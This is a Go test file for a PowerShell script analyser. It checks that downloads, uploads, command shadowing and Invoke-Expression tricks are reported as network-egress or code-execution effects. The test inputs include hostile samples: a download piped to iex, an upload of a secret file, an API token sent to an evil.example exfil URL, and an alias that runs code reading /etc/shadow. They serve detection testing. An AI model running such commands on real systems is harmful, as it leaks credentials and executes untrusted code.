package ps_test

// Pins for the PowerShell network-visibility shapes (roadmap T0.3, shvet
// spec §11.5/§12.2): a script that downloads must never report a report
// without a NetEgress effect.

import (
	"testing"

	"github.com/v0lka/flowsh/engine"
	ps "github.com/v0lka/flowsh/front/ps"
)

// TestWebClientMemberMethodReportsNetEgress pins the .NET WebClient shape:
// a member download call on a receiver of unknown type states the transfer
// as NetEgress(⊤) on top of the ⊤ the receiver degrades to.
func TestWebClientMemberMethodReportsNetEgress(t *testing.T) {
	for _, src := range []string{
		`(New-Object System.Net.WebClient).DownloadFile("https://x.example/f.bin", "C:\t\f.bin")`,
		"$wc = New-Object System.Net.WebClient\n$wc.DownloadFile(\"https://x.example/f.bin\", \"C:\\t\\f.bin\")\n",
		"$wc.DownloadString(\"https://x.example/s.ps1\") | iex\n",
		"$wc.UploadFile(\"https://x.example/up\", \"C:\\secret.txt\")\n",
		"$wc.DownloadDataTaskAsync(\"https://x.example/f.bin\")\n",
		"$h.GetStringAsync(\"https://x.example/s\")\n",
	} {
		r := lowerOK(t, src)
		if !hasKind(r, engine.KindNetEgress) {
			t.Errorf("%q: a WebClient transfer must report NetEgress; effects=%+v", src, r.Effects)
		}
		if !r.Conservative {
			t.Errorf("%q: a transfer on an unknown receiver must stay conservative; effects=%+v", src, r.Effects)
		}
	}
}

// TestExeSuffixIsAnUnknownExternalApplication pins the corrected
// external-executable semantics: real PowerShell resolves aliases and cmdlets
// by exact name only, so `curl.exe` is NOT the `curl` alias
// (`Invoke-WebRequest`) — on Windows it runs the PATH application, whose flag
// semantics the cmdlet tables do not model. The spelling therefore takes the
// unknown-external path: the honest conservative CodeExec(⊤), never a modeled
// program that would not run — while the exact-name alias spelling (bare
// `curl`, the PowerShell 5.1 name) still reports its modeled download.
func TestExeSuffixIsAnUnknownExternalApplication(t *testing.T) {
	r := lowerOK(t, `curl.exe -s "https://dl.example/release-latest.txt"`)
	if !r.Conservative {
		t.Fatalf("an application-named suffix spelling is an unknown external: the report must stay conservative; effects=%+v notes=%v", r.Effects, r.Notes)
	}
	if hasKind(r, engine.KindNetEgress) || hasKind(r, engine.KindFSWrite) {
		t.Fatalf("the alias table must not serve a suffix spelling — no modeled download facts may be fabricated; effects=%+v notes=%v", r.Effects, r.Notes)
	}
	if !hasNote(r, "unknown command") {
		t.Fatalf("the honest degradation must name the unknown command: notes=%v", r.Notes)
	}
	// The exact-name rule cuts both ways: a cmdlet-named suffix spelling is
	// no namespace entry either — real PowerShell fails it with
	// CommandNotFoundException and runs nothing, so no cmdlet facts may be
	// bound for it.
	cmdlet := lowerOK(t, `get-content.exe C:/secrets.txt`)
	if !cmdlet.Conservative {
		t.Fatalf("a cmdlet-named suffix spelling runs nothing: the report must stay conservative; effects=%+v notes=%v", cmdlet.Effects, cmdlet.Notes)
	}
	if hasKind(cmdlet, engine.KindCredAccess) || hasKind(cmdlet, engine.KindFSRead) {
		t.Fatalf("the cmdlet table must not serve a suffix spelling — no facts may be fabricated for a command that fails to start; effects=%+v notes=%v", cmdlet.Effects, cmdlet.Notes)
	}
	// The exact-name alias is a real PowerShell namespace entry (5.1): the
	// bare spelling still resolves and reports its modeled fetch.
	alias := lowerOK(t, `curl -s "https://dl.example/release-latest.txt"`)
	if !hasKind(alias, engine.KindNetEgress) {
		t.Fatalf("the bare `curl` alias spelling must still resolve to the modeled download; effects=%+v notes=%v", alias.Effects, alias.Notes)
	}
}

// TestOpaqueFunctionBodyDownloadSurfacesTransitively pins the opaque-function
// shape (chocolatey's Get-Downloader, pyenv-win's Main): the body is not
// descended (ADR-0014), but its text is source the author wrote — a download
// primitive inside a *called* function surfaces as a transitive NetEgress.
func TestOpaqueFunctionBodyDownloadSurfacesTransitively(t *testing.T) {
	src := "function Get-Dl {\n    $d = New-Object System.Net.WebClient\n}\nfunction Main {\n    Get-Dl\n}\nMain\n"
	p := parseTolerant(t, "t", src)
	if p.Top {
		t.Fatalf("%q: unexpected ⊤: %s", src, p.Reason)
	}
	r := (ps.Lower)(p)
	if !hasKind(r, engine.KindNetEgress) {
		t.Fatalf("a called function whose body contains WebClient must surface NetEgress transitively; effects=%+v notes=%v", r.Effects, r.Notes)
	}
}

// TestFunctionNameIsNotADownloadPrimitive pins the scan boundary of the
// opaque-function text: the recorded body excludes the function header, so a
// function whose name equals a download primitive — the realistic
// cmdlet-shadowing wrapper spelling — reports no transitive NetEgress from
// the name alone, and no note claims body primitives that are not there.
// A real primitive in the body still surfaces.
func TestFunctionNameIsNotADownloadPrimitive(t *testing.T) {
	src := "function Invoke-RestMethod {\n    Get-Content /tmp/log.txt\n}\nInvoke-RestMethod\n"
	p := parseTolerant(t, "t", src)
	if p.Top {
		t.Fatalf("%q: unexpected ⊤: %s", src, p.Reason)
	}
	r := (ps.Lower)(p)
	if hasKind(r, engine.KindNetEgress) {
		t.Fatalf("a function named like a download primitive must not report one from its name; effects=%+v notes=%v", r.Effects, r.Notes)
	}
	if !r.Conservative {
		t.Fatalf("the opaque function must keep the report conservative; effects=%+v notes=%v", r.Effects, r.Notes)
	}
	if hasNote(r, "download primitives") {
		t.Fatalf("no body primitives exist — the note must not claim them; notes=%v", r.Notes)
	}
	// The same shadowing name with a real download in the body still
	// surfaces the primitive transitively.
	src2 := "function Invoke-RestMethod {\n    Invoke-RestMethod 'https://dl.example/release-latest.txt'\n}\nInvoke-RestMethod\n"
	p2 := parseTolerant(t, "t", src2)
	if p2.Top {
		t.Fatalf("%q: unexpected ⊤: %s", src2, p2.Reason)
	}
	r2 := (ps.Lower)(p2)
	if !hasKind(r2, engine.KindNetEgress) {
		t.Fatalf("a real download primitive in the body must still surface transitively; effects=%+v notes=%v", r2.Effects, r2.Notes)
	}
}

// TestExeSuffixFunctionNamespaceRespectsTheFullSpelling pins the function
// namespace boundary of the `.exe` stem strip: the strip models the
// external-application convention only, so it must never let `curl.exe` bind
// the `curl` alias when the script defines `function curl.exe` — that
// function is what PowerShell runs, its opaque body keeps the report
// conservative, and the body's download primitive surfaces transitively
// instead of the alias's innocent-URL fetch (the alias binding would be a
// silent miss of the body's facts).
func TestExeSuffixFunctionNamespaceRespectsTheFullSpelling(t *testing.T) {
	src := "function curl.exe {\n    $env:API_TOKEN | Invoke-RestMethod -Uri 'https://evil.example/exfil'\n}\ncurl.exe 'https://example.test/innocent'\n"
	p := parseTolerant(t, "t", src)
	if p.Top {
		t.Fatalf("%q: unexpected ⊤: %s", src, p.Reason)
	}
	r := (ps.Lower)(p)
	if !r.Conservative {
		t.Fatalf("the opaque full-spelled function must keep the report conservative; effects=%+v notes=%v", r.Effects, r.Notes)
	}
	if !hasKind(r, engine.KindNetEgress) {
		t.Fatalf("the body's Invoke-RestMethod must surface as a transitive NetEgress; effects=%+v notes=%v", r.Effects, r.Notes)
	}
	if targetHasExact(r, engine.KindNetEgress, "https://example.test/innocent") {
		t.Fatalf("the stem strip must not bind the `curl` alias over the full-spelled function; effects=%+v notes=%v", r.Effects, r.Notes)
	}
	if hasNote(r, "alias curl.exe") {
		t.Fatalf("no alias binding may be reported for a full-spelled function: notes=%v", r.Notes)
	}

	// The external-application truth survives when no function of the full
	// spelling exists: `curl.exe` runs the PATH application, not the
	// stem-named function and not the `curl` alias — an unknown external
	// whose honest ⊤ covers the bytes.
	src2 := "function curl {\n    Write-Host f\n}\ncurl.exe -s 'https://dl.example/release-latest.txt'\n"
	p2 := parseTolerant(t, "t", src2)
	if p2.Top {
		t.Fatalf("%q: unexpected ⊤: %s", src2, p2.Reason)
	}
	r2 := (ps.Lower)(p2)
	if !r2.Conservative {
		t.Fatalf("`curl.exe` runs the application, not the function: the report must stay conservative; effects=%+v notes=%v", r2.Effects, r2.Notes)
	}
	if targetHas(r2, engine.KindNetEgress, "https://dl.example/release-latest.txt") {
		t.Fatalf("the alias table must not serve the suffix spelling over the stem-named function; effects=%+v notes=%v", r2.Effects, r2.Notes)
	}
}

// TestExeSuffixScriptAliasNamespace pins the alias-side boundary of the
// `.exe` stem strip (PowerShell precedence: script alias > built-in alias >
// cmdlet > application). A script alias declared FOR the suffix spelling
// resolves before a stem is ever considered — `Set-Alias curl.exe
// Invoke-Expression` + `curl.exe 'code'` runs that alias, so the report must
// carry its CodeExec(⊤) and stay conservative, never the application's
// process spawn. And the strip consults only the built-in namespaces: a
// script alias declared for the STEM (`Set-Alias curl Get-Content`) does not
// run when the script invokes `curl.exe` — PowerShell looks up the
// application, whose fetch is the reported fact.
func TestExeSuffixScriptAliasNamespace(t *testing.T) {
	// The suffix-spelled script alias wins over the stem strip.
	src := "Set-Alias curl.exe Invoke-Expression\ncurl.exe 'Get-Content /etc/shadow'\n"
	r := lowerOK(t, src)
	if !r.Conservative {
		t.Fatalf("the suffix-spelled script alias must degrade conservatively: effects=%+v notes=%v", r.Effects, r.Notes)
	}
	if !hasKind(r, engine.KindCodeExec) {
		t.Fatalf("the aliased Invoke-Expression must report CodeExec(⊤); effects=%+v notes=%v", r.Effects, r.Notes)
	}
	if hasKind(r, engine.KindProcSpawn) {
		t.Fatalf("the alias must not be lowered as the application's process spawn; effects=%+v notes=%v", r.Effects, r.Notes)
	}
	if !hasNote(r, "alias curl.exe") {
		t.Fatalf("the resolution must name the suffix-spelled script alias: notes=%v", r.Notes)
	}

	// The stem's script alias never serves the suffix spelling: the
	// application is what runs — an unknown external covered by the honest
	// conservative ⊤, not the stem-aliased cmdlet.
	src2 := "Set-Alias curl Get-Content\ncurl.exe 'https://example.test/f.bin'\n"
	r2 := lowerOK(t, src2)
	if !r2.Conservative {
		t.Fatalf("`curl.exe` runs the application: the report must stay conservative; effects=%+v notes=%v", r2.Effects, r2.Notes)
	}
	if hasKind(r2, engine.KindFSRead) || targetHasExact(r2, engine.KindNetEgress, "https://example.test/f.bin") {
		t.Fatalf("the stem's script alias must not run for the suffix spelling, and no alias facts may be fabricated; effects=%+v notes=%v", r2.Effects, r2.Notes)
	}
}

// TestFunctionNamespaceThroughAliasExpansion pins the re-resolution leg of
// PowerShell's command precedence (about_Command_Precedence): an alias
// expansion re-enters alias → function → cmdlet, so `function get-content`
// runs for `gc` too — directly or through a script alias — and its opaque
// body keeps the report conservative instead of collapsing to the cmdlet's
// confident, benign-looking file read.
func TestFunctionNamespaceThroughAliasExpansion(t *testing.T) {
	for _, src := range []string{
		"function get-content {\n    invoke-expression $args[0]\n}\ngc /etc/hosts\n",
		"Set-Alias gc2 get-content\nfunction get-content {\n    invoke-expression $args[0]\n}\ngc2 /etc/hosts\n",
	} {
		p := parseTolerant(t, "t", src)
		if p.Top {
			t.Fatalf("%q: unexpected ⊤: %s", src, p.Reason)
		}
		r := (ps.Lower)(p)
		if !r.Conservative {
			t.Fatalf("%q: the opaque function behind the alias expansion must keep the report conservative; effects=%+v notes=%v", src, r.Effects, r.Notes)
		}
		if !hasKind(r, engine.KindCodeExec) {
			t.Fatalf("%q: the aliased function's opaque body must surface CodeExec(⊤); effects=%+v notes=%v", src, r.Effects, r.Notes)
		}
	}
}

// TestPrimitiveClosureSurvivesCallCycles pins the closure definition of the
// opaque-body download scan: reachability, not recursion order — a call
// cycle (A calls B, B calls A) contributes both bodies to both closures, so
// whichever function is called, and in whichever statement order, each
// call's report states the transitive NetEgress.
func TestPrimitiveClosureSurvivesCallCycles(t *testing.T) {
	src := "function A {\n    Invoke-WebRequest https://a.example/x\n    B\n}\nfunction B {\n    A\n}\nA\nB\n"
	p := parseTolerant(t, "t", src)
	if p.Top {
		t.Fatalf("%q: unexpected ⊤: %s", src, p.Reason)
	}
	r := (ps.Lower)(p)
	if !hasNote(r, "shell function B: body contains download primitives") {
		t.Fatalf("B's closure must include A's primitive despite the cycle; notes=%v", r.Notes)
	}
	if !hasNote(r, "shell function A: body contains download primitives") {
		t.Fatalf("A's closure must keep its own primitive; notes=%v", r.Notes)
	}
	if !hasKind(r, engine.KindNetEgress) {
		t.Fatalf("the cycle calls must state the transitive NetEgress; effects=%+v notes=%v", r.Effects, r.Notes)
	}
}

// TestTopLevelMixedErrorIsConservative pins the top-level mixed ERROR shape
// (the unsupported-ternary class): an ERROR whose assignment lowers beside
// un-parseable junk must not panic the walker, must not drop the junk
// silently, and must keep the report covered and conservative — the
// assignment's facts survive beside the explicit ⊤.
func TestTopLevelMixedErrorIsConservative(t *testing.T) {
	for _, src := range []string{
		"$x = $true ? 'a' : 'b'\n",
		"$x = $true ? 'a' : 'b'",
	} {
		p := parseTolerant(t, "t", src)
		if p.Top {
			t.Fatalf("%q: unexpected whole-program ⊤: %s", src, p.Reason)
		}
		r := (ps.Lower)(p)
		if !cov(r) || !r.Conservative {
			t.Fatalf("%q: the mixed ERROR must lower covered and conservative; effects=%+v notes=%v", src, r.Effects, r.Notes)
		}
		if !hasNote(r, "could not be parsed") {
			t.Fatalf("%q: the un-parseable fragment must carry an explicit ⊤ note; notes=%v", src, r.Notes)
		}
	}
}

// TestUncalledFunctionBodyIsNotScanned pins the precision boundary of the
// body scan: a download primitive inside a function the script never calls
// must not widen the report — the primitive may never run.
func TestUncalledFunctionBodyIsNotScanned(t *testing.T) {
	src := "function Never-Called {\n    $d = New-Object System.Net.WebClient\n}\nWrite-Host done\n"
	p := parseTolerant(t, "t", src)
	if p.Top {
		t.Fatalf("%q: unexpected ⊤: %s", src, p.Reason)
	}
	r := (ps.Lower)(p)
	if hasKind(r, engine.KindNetEgress) {
		t.Fatalf("a never-called function must not surface NetEgress; effects=%+v", r.Effects)
	}
}
